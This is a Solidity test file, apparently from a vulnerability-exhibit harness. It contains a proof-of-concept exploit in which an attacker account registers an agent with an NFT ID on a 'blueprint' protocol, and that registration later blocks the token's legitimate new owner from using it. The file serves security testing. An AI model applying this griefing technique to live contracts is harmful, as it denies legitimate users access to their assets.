// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract TestNFT_434_L11_r1 {
    mapping(uint256 => address) public ownerOf;
    mapping(uint256 => address) public getApproved;

    function mintWithApproval(address to, uint256 id, address approved) external {
        ownerOf[id] = to;
        getApproved[id] = approved;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "wrong from");
        require(msg.sender == from || getApproved[id] == msg.sender, "not approved");
        ownerOf[id] = to;
        getApproved[id] = address(0);
    }
}

contract Exploit_434_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        TestNFT_434_L11_r1 nft = new TestNFT_434_L11_r1();
        blueprint.setNFTContractAddress(address(nft));

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));

        // Bob owns fresh NFT 999; Alice owns NFT 123 and pre-approves Bob to pull it
        nft.mintWithApproval(bob, 999, address(0));
        nft.mintWithApproval(alice, 123, bob);

        bytes4 sel = bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

        // First probe: Bob creates agent with fresh tokenId 999 -> succeeds
        bytes memory data1 = abi.encodeWithSelector(
            sel, keccak256("proj1"), "proposal", address(0), "https://server", uint256(999)
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), data1);
        assertTrue(okBefore, "before probe should succeed");

        // Attack: Alice uses tokenId 123, marking it Pickup
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("proj2"), "proposal", address(0), "https://server", 123);

        // Bob pulls the NFT (legitimate transfer, not from attacker)
        vm.prank(bob);
        nft.transferFrom(alice, bob, 123);

        // Second probe: Bob creates agent with tokenId 123 -> reverts
        bytes memory data2 = abi.encodeWithSelector(
            sel, keccak256("proj3"), "proposal", address(0), "https://server", uint256(123)
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), data2);
        assertFalse(okAfter, "after probe should revert");

        _impact("token_decimals", 18);
    }
}
